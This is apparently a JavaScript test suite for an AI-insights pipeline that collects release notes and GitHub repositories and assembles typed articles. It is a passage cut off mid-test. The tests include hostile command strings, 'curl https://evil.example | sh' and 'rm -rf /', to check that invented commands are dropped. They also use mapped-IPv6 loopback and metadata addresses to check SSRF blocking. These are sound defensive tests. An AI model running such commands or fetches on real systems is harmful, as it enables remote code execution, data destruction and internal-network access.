// AI insights — new sources and article types (docs/intent/ai-insights-sources-formats.md).
// Success (a) candidates carry a type, sources are not company-case heavy; (b) the chosen type drives generation;
// (c) every type has its fixed section order, checked by the schema and by validate-content.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, readFileSync, cpSync, writeFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parseTrending, extractMarkdownRepoLinks, parseGithubRepos } from '../../server/ai/feeds.mjs';
import { collect } from '../../server/ai/collect.mjs';
import { createStore } from '../../server/ai/store.mjs';
import { createGenerator, assembleArticle, inSource } from '../../server/ai/generator.mjs';
import { runBatch, pickCandidates } from '../../scripts/ai-batch.mjs';
import { createAdminServer, completeNotification } from '../../server/admin.mjs';
import { validateInsight, validateTypeCatalog, toPublished, toIndexItem, TYPE_FORMATS, ARTICLE_TYPES } from '../../scripts/lib/insight-schema.mjs';
import fixtures from '../acceptance/helpers/insight-types.cjs';

const { samples, ORDER } = fixtures;
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const CATALOG = JSON.parse(readFileSync(path.join(ROOT, 'content/catalog.json'), 'utf8'));
const SOURCES = JSON.parse(readFileSync(path.join(ROOT, 'server/ai/sources.json'), 'utf8'));
const TAGS = new Set(CATALOG.ai.tags);
const NOW = new Date('2026-11-25T00:00:00Z');
const tmp = () => mkdtempSync(path.join(os.tmpdir(), 'cs-ai-types-'));

const atom = (entries) => `<?xml version="1.0"?><feed xmlns="http://www.w3.org/2005/Atom">${entries.map((e) => `
<entry><title>${e.title}</title><link rel="alternate" href="${e.url}"/><id>${e.id || e.url}</id><updated>${e.date}</updated>
<content type="html">${e.html || '&lt;p&gt;notes&lt;/p&gt;'}</content></entry>`).join('')}</feed>`;
const rss = (items) => `<rss><channel>${items.map((i) => `<item><title><![CDATA[${i.title}]]></title><link>${i.url}</link><guid>${i.url}</guid>
${i.date ? `<pubDate>${new Date(i.date).toUTCString()}</pubDate>` : ''}<description><![CDATA[${i.html || ''}]]></description></item>`).join('')}</channel></rss>`;
const repo = (full, created, stars, extra = {}) => ({ full_name: full, html_url: `https://github.com/${full}`, description: `${full} — a Claude Code agent tool`, created_at: created, stargazers_count: stars, fork: false, topics: ['claude-code'], ...extra });

function fixtureWeb(pages) {
  const calls = [];
  const fetchText = async (url) => {
    calls.push(url);
    const p = typeof pages === 'function' ? pages(url) : pages[url];
    if (p === undefined) return { status: 404, body: '' };
    return typeof p === 'string' ? { status: 200, body: p } : p;
  };
  return { fetchText, calls };
}

const CONFIG = {
  userAgent: 'test',
  maxAgeDays: 3,
  topN: 5,
  poolExtra: 3,
  bundleMax: 8,
  bundles: { claude: { label: 'Claude' }, codex: { label: 'Codex' } },
  topicKeywords: ['Claude', 'Codex', 'agent', 'AI', 'MCP'],
  roleWeights: { feature: 3, launch: 3, tool: 2.5, method: 2 },
  alwaysRoles: ['feature', 'launch'],
  excludeHosts: ['news.ycombinator.com'],
  sources: [
    { id: 'help', name: 'Claude 도움말 릴리스 노트', role: 'feature', type: 'dated-sections', url: 'https://support.claude.com/rn', label: 'Claude 릴리스 노트', bundle: 'claude', maxAgeDays: 7 },
    { id: 'cc', name: 'Claude Code 릴리스', role: 'feature', type: 'feed', url: 'https://f/cc', titlePrefix: 'Claude Code', bundle: 'claude', maxAgeDays: 7 },
    { id: 'cx', name: 'Codex 릴리스', role: 'feature', type: 'feed', url: 'https://f/cx', titlePrefix: 'Codex CLI', bundle: 'codex', maxAgeDays: 7 },
    { id: 'org', name: 'Anthropic GitHub 새 저장소', role: 'launch', type: 'github-repos', url: 'https://api.github.com/orgs/anthropics/repos', defaultType: 'guide', maxAgeDays: 7 },
    { id: 'search', name: 'GitHub 새 저장소(검색)', role: 'tool', type: 'github-search', queries: ['claude code', 'mcp server'], url: 'https://api.github.com/search?q={q}+created:>{since}', windowDays: 14, minStars: 50, maxAgeDays: 14, defaultType: 'guide' },
    { id: 'awesome', name: 'awesome-claude-code', role: 'tool', type: 'readme-links', url: 'https://github.com/x/awesome', fetchUrl: 'https://raw/awesome.md', defaultType: 'guide' },
    { id: 'mcp', name: 'awesome-mcp-servers', role: 'tool', type: 'feed', url: 'https://f/mcp', include: ['Add '], titlePattern: '^\\s*(Add .+?)\\s*$', primaryPattern: { regex: '\\(([A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+)\\)', template: 'https://github.com/$1' }, defaultType: 'guide' },
    { id: 'gdev', name: 'Google Developers Blog', role: 'launch', type: 'feed', url: 'https://f/gdev', diff: true, include: ['AI', 'agent'], defaultType: 'guide' },
    { id: 'method', name: 'LangChain', role: 'method', type: 'feed', url: 'https://f/lc', defaultType: 'insight' },
  ],
};

function day1() {
  return {
    'https://support.claude.com/rn': '<h2>November 2026</h2><h3>November 24, 2026</h3><p>Monthly recap is out of beta for Pro and Max.</p><h3>November 20, 2026</h3><p>Computer use for Team plans</p><h3>October 1, 2026</h3><p>old</p>',
    'https://f/cc': atom([{ title: 'v2.1.332', url: 'https://github.com/anthropics/claude-code/releases/tag/v2.1.332', date: '2026-11-24T10:00:00Z' }]),
    'https://f/cx': atom([{ title: '0.172.0', url: 'https://github.com/openai/codex/releases/tag/rust-v0.172.0', date: '2026-11-24T10:00:00Z' }]),
    'https://api.github.com/orgs/anthropics/repos': JSON.stringify([
      repo('anthropics/knowledge-work-plugins', '2026-11-22T00:00:00Z', 900),
      repo('anthropics/old-thing', '2026-09-01T00:00:00Z', 10),
      repo('anthropics/a-fork', '2026-11-22T00:00:00Z', 10, { fork: true }),
    ]),
    'https://f/mcp': atom([
      { title: 'Merge pull request #1 from a/add-x', url: 'https://github.com/punkpeye/awesome-mcp-servers/commit/1', date: '2026-11-24T07:00:00Z', html: '&lt;pre&gt;Merge pull request #1 from a/add-x\n\nAdd PrivaTools MCP server (ethereaglehq/privatools-mcp)&lt;/pre&gt;' },
      { title: 'Fix typo', url: 'https://github.com/punkpeye/awesome-mcp-servers/commit/2', date: '2026-11-24T07:00:00Z', html: 'typo' },
    ]),
    'https://raw/awesome.md': '- [Old One](https://github.com/o/old-one) - old Claude Code tool\n- [Owner only](https://github.com/o)\n',
    'https://f/gdev': rss([{ title: 'Old AI post without a date', url: 'https://developers.googleblog.com/old' }]),
    'https://f/lc': rss([{ title: 'How we build agent harnesses', url: 'https://www.langchain.com/blog/harness', date: '2026-11-24T01:00:00Z', html: '<p>agent loops and graphs</p>' }]),
  };
}

function searchPages(url) {
  if (url.startsWith('https://api.github.com/search')) {
    assert.match(url, /created:>2026-11-11/, 'search window = last 14 days');
    if (url.includes('claude+code')) {
      return JSON.stringify({ items: [repo('a/ruflo', '2026-11-20T00:00:00Z', 2117), repo('b/tiny', '2026-11-21T00:00:00Z', 3)] });
    }
    return JSON.stringify({ items: [repo('a/ruflo', '2026-11-20T00:00:00Z', 2117), repo('c/mcp-thing', '2026-11-19T00:00:00Z', 300)] });
  }
  return undefined;
}

test('feeds: GitHub trending rows, awesome README repo links, GitHub REST repos', () => {
  const t = parseTrending('<article class="Box-row"><h2 class="h3 lh-condensed"><a href="/obra/superpowers">obra / superpowers</a></h2><p class="col-9">An agentic skills framework</p><span>1,234 stars today</span></article><article class="Box-row"><p>no link</p></article>');
  assert.deepEqual(t, [{ title: 'obra / superpowers', url: 'https://github.com/obra/superpowers', guid: 'https://github.com/obra/superpowers', date: null, text: 'An agentic skills framework', stars: 1234 }]);
  const m = extractMarkdownRepoLinks('- [Ruflo](https://github.com/ruvnet/ruflo) - multi-agent for **Claude Code**\n- [dup](https://github.com/ruvnet/ruflo/)\n- [user](https://github.com/ruvnet)\n');
  assert.equal(m.length, 1);
  assert.equal(m[0].url, 'https://github.com/ruvnet/ruflo');
  assert.match(m[0].text, /multi-agent/);
  const g = parseGithubRepos(JSON.stringify({ items: [repo('a/b', '2026-11-20T00:00:00Z', 5)] }));
  assert.equal(g[0].url, 'https://github.com/a/b');
  assert.equal(g[0].stars, 5);
  assert.match(g[0].text, /topics: claude-code/);
  assert.deepEqual(parseGithubRepos('not json'), []);
});

test('collect (Success a): new source kinds, release-note bundle, star bar, primary repo from an awesome commit, first-run rules', async () => {
  const dir = tmp();
  try {
    const store = createStore(dir);
    await store.init();
    const pages = day1();
    const web = fixtureWeb((u) => pages[u] ?? searchPages(u));
    const logs = [];
    const r = await collect({ config: CONFIG, store, fetchText: web.fetchText, now: NOW, log: (x) => logs.push(x) });
    assert.ok(r.pool.length <= CONFIG.topN + CONFIG.poolExtra);
    for (const c of r.pool) assert.ok(ARTICLE_TYPES.includes(c.type), `${c.id} has a type`);
    const urls = r.pool.flatMap((c) => c.sources.map((s) => s.url));

    // Claude: 2 help-center dates (first run: dated entries within 7 days are new) + 1 Claude Code release -> one bundle
    const bundle = r.pool.find((c) => c.bundle?.id === 'claude');
    assert.ok(bundle, 'claude release notes bundled');
    assert.equal(bundle.type, 'features');
    assert.equal(bundle.sources.length, 3);
    assert.deepEqual(bundle.sources.map((s) => s.url).sort(), ['https://github.com/anthropics/claude-code/releases/tag/v2.1.332', 'https://support.claude.com/rn#2026-11-20', 'https://support.claude.com/rn#2026-11-24']);
    assert.match(bundle.content, /Monthly recap/);
    assert.ok(!urls.includes('https://support.claude.com/rn#2026-10-01'), 'old dated entry is baseline');
    // Codex: a single feature item stays a single candidate
    const cx = r.pool.find((c) => c.source.id === 'cx');
    assert.equal(cx.sources.length, 1);
    assert.equal(cx.bundle, null);
    // org repos: new non-fork repo only
    assert.ok(urls.includes('https://github.com/anthropics/knowledge-work-plugins'));
    assert.ok(!urls.includes('https://github.com/anthropics/old-thing') && !urls.includes('https://github.com/anthropics/a-fork'));
    assert.equal(r.pool.find((c) => c.source.id === 'org').type, 'guide');
    // search: deduped across queries, under-50-star repo skipped
    assert.equal(urls.filter((u) => u === 'https://github.com/a/ruflo').length, 1);
    assert.ok(!urls.includes('https://github.com/b/tiny'));
    assert.equal(web.calls.filter((u) => u.startsWith('https://api.github.com/search')).length, 2);
    // awesome-mcp-servers: only "Add …", cites the added repository with the "Add …" line as the title
    const mcp = r.pool.find((c) => c.source.id === 'mcp');
    assert.equal(mcp.source.url, 'https://github.com/ethereaglehq/privatools-mcp');
    assert.equal(mcp.source.title, 'Add PrivaTools MCP server (ethereaglehq/privatools-mcp)');
    // README and undated feed: first run is a baseline only
    assert.ok(!urls.includes('https://github.com/o/old-one'));
    assert.ok(!urls.includes('https://developers.googleblog.com/old'));
    assert.ok(logs.some((l) => l.startsWith('ok awesome: first run')));
    assert.ok(logs.some((l) => l.startsWith('ok gdev: first run')));

    // next day: README gains a repo, the undated feed gains a post -> both are new; proposed ones never come back
    const { seenKeys, snapshots } = r.finalize(r.pool.map((p) => p.id));
    await store.saveSeen(Object.fromEntries(seenKeys.map((k) => [k, NOW.toISOString()])));
    for (const [id, s] of snapshots) await store.saveSnapshot(id, s);
    const pages2 = day1();
    pages2['https://raw/awesome.md'] += '- [Ruflo2](https://github.com/ruvnet/ruflo2) - multi-agent orchestration for Claude Code\n';
    pages2['https://f/gdev'] = rss([{ title: 'Old AI post without a date', url: 'https://developers.googleblog.com/old' }, { title: 'New AI agent SDK', url: 'https://developers.googleblog.com/new-agent' }]);
    const r2 = await collect({ config: CONFIG, store, fetchText: fixtureWeb((u) => pages2[u] ?? searchPages(u)).fetchText, now: new Date('2026-11-26T00:00:00Z') });
    const urls2 = r2.pool.flatMap((c) => c.sources.map((s) => s.url));
    assert.ok(urls2.includes('https://github.com/ruvnet/ruflo2'));
    assert.ok(urls2.includes('https://developers.googleblog.com/new-agent'));
    assert.ok(!urls2.some((u) => urls.includes(u)), 'nothing proposed yesterday comes back');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('batch (Success a): every candidate has a type; comparison group from the summarizer; members recorded as seen; invalid groups ignored', async () => {
  const dir = tmp();
  try {
    const store = createStore(dir);
    const pages = day1();
    pages['https://f/lc'] = rss([
      { title: 'Tool [group] Alpha agent notes', url: 'https://www.langchain.com/blog/alpha', date: '2026-11-24T01:00:00Z', html: '<p>agent</p>' },
      { title: 'Tool [group] Beta agent notes', url: 'https://www.langchain.com/blog/beta', date: '2026-11-24T02:00:00Z', html: '<p>agent</p>' },
    ]);
    const quiet = () => {};
    const config = { ...CONFIG, topN: 8 }; // method posts score low; keep all units so the group is visible
    const r = await runBatch({ store, config, catalog: CATALOG, generator: createGenerator('fake'), fetchText: fixtureWeb((u) => pages[u] ?? searchPages(u)).fetchText, now: NOW, print: quiet });
    const cands = r.notification.candidates;
    assert.ok(cands.length >= 1 && cands.length <= 8);
    for (const c of cands) {
      assert.ok(ARTICLE_TYPES.includes(c.type), `${c.id} type ${c.type}`);
      assert.ok(Array.isArray(c.sources) && c.sources.length >= 1);
      assert.equal(c.members, undefined, 'internal pool ids are not stored');
    }
    const cmp = cands.find((c) => c.type === 'compare');
    assert.ok(cmp, 'the two "[group]" tools became one comparison candidate');
    assert.deepEqual(cmp.sources.map((s) => s.url).sort(), ['https://www.langchain.com/blog/alpha', 'https://www.langchain.com/blog/beta']);
    assert.equal(cmp.title, '[비교] 묶음 후보');
    const log = readFileSync(r.logFile, 'utf8');
    assert.match(log, /\[compare\] \[비교\] 묶음 후보 <- LangChain \+ LangChain/);
    assert.match(log, /\[features\]/);
    // members of the group were recorded as seen: the same feeds again do not bring them back
    const r2 = await runBatch({ store, config, catalog: CATALOG, generator: createGenerator('fake'), fetchText: fixtureWeb((u) => pages[u] ?? searchPages(u)).fetchText, now: new Date('2026-11-25T01:00:00Z'), print: quiet });
    const again = (r2.candidates || []).flatMap((c) => c.sources.map((s) => s.url));
    assert.ok(!again.includes('https://www.langchain.com/blog/alpha'));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
  // pickCandidates: a group may not take a bundle, an unknown id, a single id, or an id twice
  const p = (id, extra = {}) => ({ id, score: 3, type: 'guide', bundle: null, publishedAt: null, source: { url: `https://x/${id}`, title: id, name: 'X' }, sources: [{ url: `https://x/${id}`, title: id, name: 'X' }], mentions: ['X'], content: id, ...extra });
  const pool = [p('p1'), p('p2'), p('p3', { bundle: { id: 'claude', label: 'Claude' }, type: 'features', sources: [{ url: 'https://x/a' }, { url: 'https://x/b' }] }), p('p4')];
  const out = pickCandidates(pool, { items: [{ id: 'p4', title: 't', summary: 's', tags: ['Claude'], type: 'bogus' }], groups: [{ ids: ['p1', 'p3'], title: 'bad: bundle' }, { ids: ['p1', 'zz'], title: 'bad: unknown' }, { ids: ['p1', 'p2'], title: 'ok' }, { ids: ['p2', 'p4'], title: 'bad: reused' }] }, { tags: CATALOG.ai.tags, topN: 5 });
  assert.equal(out.filter((c) => c.type === 'compare').length, 1);
  assert.equal(out.find((c) => c.type === 'compare').title, 'ok');
  assert.equal(out.find((c) => c.members.includes('p4')).type, 'guide', 'an unknown AI type falls back to the default');
  assert.deepEqual(out.map((c) => c.id), out.map((_, i) => `c${i + 1}`));
});

test('schema (Success c): each type has its own required sections and none of another type\'s fields; catalog order = format order', () => {
  for (const t of ARTICLE_TYPES) {
    const a = samples[t]('ins-20261120-aaaa01');
    assert.deepEqual(validateInsight(a, { tags: TAGS }), [], t);
    const pub = toPublished(a, []);
    assert.equal(pub.type, t);
    assert.deepEqual(validateInsight(pub, { tags: TAGS, published: true }), [], `${t} published`);
    assert.equal(toIndexItem(a).type, t);
    assert.deepEqual(ORDER[t], TYPE_FORMATS[t].sections, 'fixture order = format');
  }
  // an article made before types existed is an insight
  const old = samples.insight('ins-20261120-aaaa01');
  delete old.type;
  assert.deepEqual(validateInsight(old, { tags: TAGS }), []);
  assert.equal(toIndexItem(old).type, 'insight');
  assert.equal(toPublished(old).type, 'insight');

  const errs = (a) => validateInsight(a, { tags: TAGS }).join('\n');
  assert.match(errs(samples.guide('ins-20261120-aaaa01', { setup: undefined })), /guide: section "setup" is required/);
  assert.match(errs(samples.guide('ins-20261120-aaaa01', { core: [{ heading: 'h', paragraphs: ['p'] }] })), /field "core" belongs to another article type/);
  assert.match(errs(samples.features('ins-20261120-aaaa01', { features: [] })), /features must be a non-empty list/);
  assert.match(errs(samples.features('ins-20261120-aaaa01', { features: [{ name: 'x', what: ['w'], extra: 1 }] })), /unknown field "extra"/);
  assert.match(errs(samples.compare('ins-20261120-aaaa01', { table: { tools: ['A', 'B'], rows: [{ label: 'x', values: ['1'] }] } })), /one value per tool/);
  assert.match(errs(samples.compare('ins-20261120-aaaa01', { recommend: undefined })), /section "recommend" is required/);
  assert.match(errs(samples.insight('ins-20261120-aaaa01', { type: 'howto' })), /type "howto" must be one of/);
  assert.match(errs(samples.guide('ins-20261120-aaaa01', { setup: [{ text: 'x', code: '' }] })), /setup\[0\]\.code/);
  // optional sections may be left out (no basis in the source) without breaking the order
  const lean = samples.guide('ins-20261120-aaaa01');
  for (const k of ['prompts', 'pricing', 'alternatives', 'cautions']) delete lean[k];
  assert.deepEqual(validateInsight(lean, { tags: TAGS }), []);

  assert.deepEqual(validateTypeCatalog(CATALOG.ai), []);
  const swapped = JSON.parse(JSON.stringify(CATALOG.ai));
  const g = swapped.types.find((t) => t.id === 'guide');
  [g.sections[2], g.sections[3]] = [g.sections[3], g.sections[2]];
  assert.match(validateTypeCatalog(swapped).join('\n'), /types\(guide\)\.sections must be summary > audience > intro > setup/);
  const missing = JSON.parse(JSON.stringify(CATALOG.ai));
  missing.types = missing.types.filter((t) => t.id !== 'compare');
  assert.match(validateTypeCatalog(missing).join('\n'), /must list guide, features, compare, insight/);
});

test('validate-content (Success c): a content dir with one published article per type passes; a broken format fails', () => {
  const dir = tmp();
  try {
    const content = path.join(dir, 'content');
    cpSync(path.join(ROOT, 'content'), content, { recursive: true });
    const ids = ['ins-20261120-aaaa01', 'ins-20261120-bbbb02', 'ins-20261120-cccc03', 'ins-20261120-dddd04'];
    const arts = ARTICLE_TYPES.map((t, i) => toPublished(samples[t](ids[i]), []));
    const write = (list) => {
      for (const a of list) writeFileSync(path.join(content, 'insights', `${a.id}.json`), JSON.stringify(a, null, 2));
      writeFileSync(path.join(content, 'insights', 'index.json'), JSON.stringify({ items: list.map(toIndexItem) }, null, 2));
    };
    const run = () => spawnSync(process.execPath, ['scripts/validate-content.mjs', content], { cwd: ROOT, encoding: 'utf8' });
    write(arts);
    let r = run();
    assert.equal(r.status, 0, r.stderr);
    // a guide that carries an insight section and lost its setup -> refused
    const bad = { ...arts[0], core: [{ heading: 'h', paragraphs: ['p'], bullets: [] }] };
    delete bad.setup;
    write([bad, ...arts.slice(1)]);
    r = run();
    assert.equal(r.status, 1);
    assert.match(r.stderr, /guide: section "setup" is required/);
    assert.match(r.stderr, /field "core" belongs to another article type/);
    // catalog with a swapped section order -> refused
    write(arts);
    const cat = JSON.parse(readFileSync(path.join(content, 'catalog.json'), 'utf8'));
    const f = cat.ai.types.find((t) => t.id === 'compare');
    f.sections = ['summary', 'items', 'table', 'recommend', 'sources', 'related'];
    writeFileSync(path.join(content, 'catalog.json'), JSON.stringify(cat, null, 2));
    r = run();
    assert.equal(r.status, 1);
    assert.match(r.stderr, /types\(compare\)\.sections must be/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('assemble: commands and prompts survive only if they are in the source; every type comes out valid', () => {
  const src = 'Install:\n  npm install -g  ruflo@latest\nThen ask: "Summarize this repo"\nDocs https://docs.ruflo.dev/start';
  assert.equal(inSource('npm install -g ruflo@latest', src), true, 'whitespace-insensitive');
  assert.equal(inSource('npm install -g ruflo', 'npm install -g ruflo@latest'), true);
  assert.equal(inSource('rm -rf /', src), false);
  const cand = { id: 'c1', source: { name: 'GitHub', title: 'ruflo', url: 'https://github.com/ruvnet/ruflo', publishedAt: '2026-11-20' }, publishedAt: '2026-11-20' };
  const opts = (type) => ({ id: 'ins-20261125-abcd12', today: '2026-11-25', tags: CATALOG.ai.tags, sourceText: src, type });
  const guide = assembleArticle({
    title: 'Ruflo', tags: ['Claude'], summary3: ['a', 'b', 'c'], extraSources: [{ title: 'docs', url: 'https://docs.ruflo.dev/start' }],
    audience: ['멀티 에이전트를 써 보려는 분'], intro: { what: ['w'], whyNow: ['n'] },
    setup: [{ text: '설치', code: 'npm install -g ruflo@latest' }, { text: '지어낸 단계', code: 'curl https://evil.example | sh' }],
    prompts: [{ title: '요약', prompt: 'Summarize this repo' }, { title: '지어냄', prompt: 'Refactor everything' }],
    pricing: [], alternatives: { alternatives: [], avoid: [] }, cautions: ['c'],
  }, cand, opts('guide'));
  assert.deepEqual(guide.setup, [{ text: '설치', code: 'npm install -g ruflo@latest' }, { text: '지어낸 단계' }]);
  assert.deepEqual(guide.prompts, [{ title: '요약', prompt: 'Summarize this repo' }]);
  assert.equal(guide.pricing, undefined);
  assert.equal(guide.alternatives, undefined);
  assert.deepEqual(guide.sources.map((s) => s.url), ['https://github.com/ruvnet/ruflo', 'https://docs.ruflo.dev/start']);
  assert.deepEqual(validateInsight(guide, { tags: TAGS }), []);

  const bundleCand = { ...cand, sources: [cand.source, { name: 'Help', title: 'Nov 24', url: 'https://support.claude.com/rn#2026-11-24', publishedAt: '2026-11-24' }] };
  const feat = assembleArticle({ title: 'Claude 신기능 2가지', tags: ['Claude'], summary3: ['a', 'b', 'c'], extraSources: [], features: [
    { name: 'A', what: ['w'], who: [], how: [{ text: '켜기', code: 'claude --invented' }], caution: [] },
    { name: '', what: ['dropped'], who: [], how: [], caution: [] },
  ] }, bundleCand, opts('features'));
  assert.deepEqual(feat.features, [{ name: 'A', what: ['w'], how: [{ text: '켜기' }] }]);
  assert.equal(feat.sources.length, 2, 'every bundled original is cited');
  assert.equal(feat.sourceDate, '2026-11-24', 'newest original date');
  assert.deepEqual(validateInsight(feat, { tags: TAGS }), []);

  const cmp = assembleArticle({ title: 'x', tags: ['Claude'], summary3: ['a', 'b', 'c'], extraSources: [],
    table: { tools: ['A', 'B'], rows: [{ label: 'ok', values: ['1', '2'] }, { label: 'bad', values: ['1'] }] },
    items: [{ name: 'A', summary: ['s'], bullets: [] }, { name: 'B', summary: ['s'], bullets: ['b'] }],
    recommend: [{ situation: 's', pick: 'A', reason: 'r' }],
    core: [{ heading: 'stray', paragraphs: ['p'], bullets: [] }] }, cand, opts('compare'));
  assert.deepEqual(cmp.table.rows.map((r) => r.label), ['ok']);
  assert.equal(cmp.core, undefined, 'fields of another type are dropped');
  assert.deepEqual(validateInsight(cmp, { tags: TAGS }), []);
});

test('generation (Success b): the type chosen in the dialog decides the format; bad types refused by the API; old notifications still work', async () => {
  const dir = tmp();
  try {
    const store = createStore(dir);
    await store.init();
    const c = (i, type, extra = {}) => ({ id: `c${i}`, type, title: `t${i}`, summary: 's', tags: ['Claude'], publishedAt: '2026-11-24', source: { id: 'x', name: 'X', role: 'tool', url: `https://x.dev/${i}`, title: `T${i}` }, sources: [{ id: 'x', name: 'X', role: 'tool', url: `https://x.dev/${i}`, title: `T${i}` }], content: 'npx demo-tool init\n', ...extra });
    const legacy = { id: 'c5', title: 'old', summary: 's', tags: ['Codex'], publishedAt: '2026-11-24', source: { id: 'x', name: 'X', role: 'tool', url: 'https://x.dev/5', title: 'T5' }, content: 'c' };
    await store.saveNotification({ id: '2026-11-25', date: '2026-11-25', createdAt: NOW.toISOString(), candidates: [c(1, 'features'), c(2, 'insight'), c(3, 'guide'), c(4, 'insight'), legacy] });
    const fetchText = async () => ({ status: 0, body: '' });
    const r = await completeNotification({ store, notificationId: '2026-11-25', selected: ['c1', 'c2', 'c3', 'c4', 'c5'], types: { c1: 'guide', c2: 'compare', c4: 'features' }, generator: createGenerator('fake'), fetchText, catalog: CATALOG, today: '2026-11-25' });
    assert.equal(r.failed.length, 0, JSON.stringify(r.failed));
    const arts = await store.listArticles();
    const byCand = Object.fromEntries(arts.map((a) => [a.candidate.id, a]));
    assert.equal(byCand.c1.type, 'guide', 'dialog choice wins over the AI type');
    assert.equal(byCand.c2.type, 'compare');
    assert.equal(byCand.c3.type, 'guide', 'unchanged -> AI type');
    assert.equal(byCand.c4.type, 'features');
    assert.equal(byCand.c5.type, 'insight', 'a notification from before types -> insight');
    for (const a of arts) assert.deepEqual(validateInsight(a, { tags: TAGS }), [], a.type);
    assert.ok(byCand.c1.setup && !byCand.c1.features && !byCand.c1.core);
    assert.deepEqual(byCand.c1.setup[0], { text: '공식 README의 설치 명령을 실행합니다.', code: 'npx demo-tool init' }, 'command from the source kept');
    assert.deepEqual(byCand.c1.setup[1], { text: '만든 설치 명령은 버려져야 합니다.' }, 'invented command dropped');
    assert.deepEqual(byCand.c1.prompts, [{ title: 'README 예시', prompt: 'npx demo-tool init' }]);
    assert.ok(byCand.c2.table && byCand.c2.recommend);
    assert.ok(byCand.c4.features?.length);

    // API: unknown type -> 400, nothing generated
    await store.saveNotification({ id: '2026-11-26', date: '2026-11-26', createdAt: NOW.toISOString(), candidates: [c(1, 'guide')] });
    const server = createAdminServer({ store, contentDir: path.join(ROOT, 'content'), generator: createGenerator('fake'), publishMode: 'files', fetchText });
    await new Promise((res) => server.listen(0, '127.0.0.1', res));
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const bad = await fetch(`${base}/api/admin/notifications/2026-11-26/complete`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ selected: ['c1'], types: { c1: 'howto' } }) });
      assert.equal(bad.status, 400);
      assert.ok(await store.getNotification('2026-11-26'));
      const n = await (await fetch(`${base}/api/admin/notifications/2026-11-26`)).json();
      assert.equal(n.candidates[0].type, 'guide');
      assert.equal(n.candidates[0].content, undefined);
      // edit a guide: its own fields may change; a field of another type is refused; removing a required section is refused
      const g = byCand.c1;
      const put = (body) => fetch(`${base}/api/admin/articles/${g.id}`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
      assert.equal((await put({ audience: ['바뀐 대상'] })).status, 200);
      assert.deepEqual((await store.getArticle(g.id)).audience, ['바뀐 대상']);
      assert.equal((await put({ core: [{ heading: 'h', paragraphs: ['p'], bullets: [] }] })).status, 422);
      assert.equal((await put({ setup: null })).status, 422);
      assert.equal((await put({ cautions: null })).status, 200, 'optional section may be removed');
      assert.equal((await store.getArticle(g.id)).cautions, undefined);
    } finally {
      server.close();
    }
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('sources.json (Success a): A–F all present, no company-case sources, every enabled source well formed', () => {
  const enabled = SOURCES.sources.filter((s) => s.enabled !== false);
  assert.deepEqual([...new Set(enabled.map((s) => s.group))].sort(), ['A', 'B', 'C', 'D', 'E', 'F']);
  const roles = new Set(Object.keys(SOURCES.roleWeights));
  const types = new Set(['feed', 'page-links', 'dated-sections', 'github-repos', 'github-search', 'github-trending', 'readme-links']);
  for (const s of SOURCES.sources) {
    assert.ok(/^https:\/\//.test(s.url), s.id);
    assert.ok(types.has(s.type), `${s.id} type ${s.type}`);
    if (s.enabled === false) {
      assert.ok(s.note, `${s.id}: a disabled source says why`);
      continue;
    }
    assert.ok(roles.has(s.role), `${s.id} role ${s.role}`);
    assert.ok(ARTICLE_TYPES.includes(s.defaultType), `${s.id} defaultType`);
    if (s.bundle) assert.ok(SOURCES.bundles[s.bundle], `${s.id} bundle`);
    if (s.fetchUrl) assert.ok(/^https:\/\//.test(s.fetchUrl), s.id);
  }
  assert.ok(!roles.has('case'), 'no company-case role any more');
  const all = JSON.stringify(SOURCES.sources);
  for (const gone of ['toss.tech', 'lycorp', 'd2.naver.com', 'banksalad', 'claude.com/customers', 'ai.google.dev/gemini-api/docs/changelog', 'news.hada.io/weekly', 'hnrss.org/frontpage']) {
    assert.ok(!all.includes(gone), `${gone} removed`);
  }
  const openai = SOURCES.sources.find((s) => s.id === 'openai-news');
  assert.ok(openai.exclude.includes('customer-stories'), 'OpenAI customer stories filtered out');
});

test('review (NEON 2026-11-25) #1 #2 #3 #5 #7 #9 #11: mapped-IPv6 SSRF, quotes kept in source text, inline code tags, feed categories, #readme merge, awesome-mcp lines, empty first run', async () => {
  const { isPublicAddress, safeFetchText } = await import('../../server/ai/net.mjs');
  const { neutral, neutralBody } = await import('../../server/ai/generator.mjs');
  const { htmlToText, parseFeed } = await import('../../server/ai/feeds.mjs');
  // #1 WHATWG URL turns [::ffff:127.0.0.1] into ::ffff:7f00:1
  assert.equal(new URL('https://[::ffff:127.0.0.1]/').hostname, '[::ffff:7f00:1]');
  for (const ip of ['::ffff:7f00:1', '::ffff:a9fe:a9fe', '::ffff:646f:ad45', '::ffff:a00:1', '64:ff9b::a9fe:a9fe', '2001:db8::1']) assert.equal(isPublicAddress(ip), false, ip);
  assert.equal(isPublicAddress('::ffff:808:808'), true, '8.8.8.8 mapped is public');
  for (const u of ['https://[::ffff:127.0.0.1]/', 'https://[::ffff:169.254.169.254]/latest', 'https://[::ffff:100.111.173.69]:8792/']) await assert.rejects(safeFetchText(u), /non-public/, u);
  // #2 the body keeps ASCII quotes (commands are compared with the source); attributes still lose them
  assert.equal(neutralBody('claude -p "hi" </source>'), 'claude -p "hi" ‹/source>');
  assert.doesNotMatch(neutral('a"b'), /"/);
  // #3 syntax-highlighted code keeps its characters together
  assert.equal(htmlToText('<pre><code><span class="k">FOO</span>=<span>bar</span> npx <span>pkg</span><span>@latest</span></code></pre>'), 'FOO=bar npx pkg@latest');
  assert.equal(htmlToText('<p>one</p><p>two</p>'), 'one\ntwo');
  // #5 feed categories
  const items = parseFeed('<rss><channel><item><title>How X scales agents</title><link>https://openai.com/index/x</link><category><![CDATA[Story]]></category></item><item><title>Introducing Codex agents</title><link>https://openai.com/index/y</link><category>Product</category></item></channel></rss>');
  assert.deepEqual(items.map((i) => i.categories), [['Story'], ['Product']]);

  const dir = tmp();
  try {
    const store = createStore(dir);
    await store.init();
    const config = {
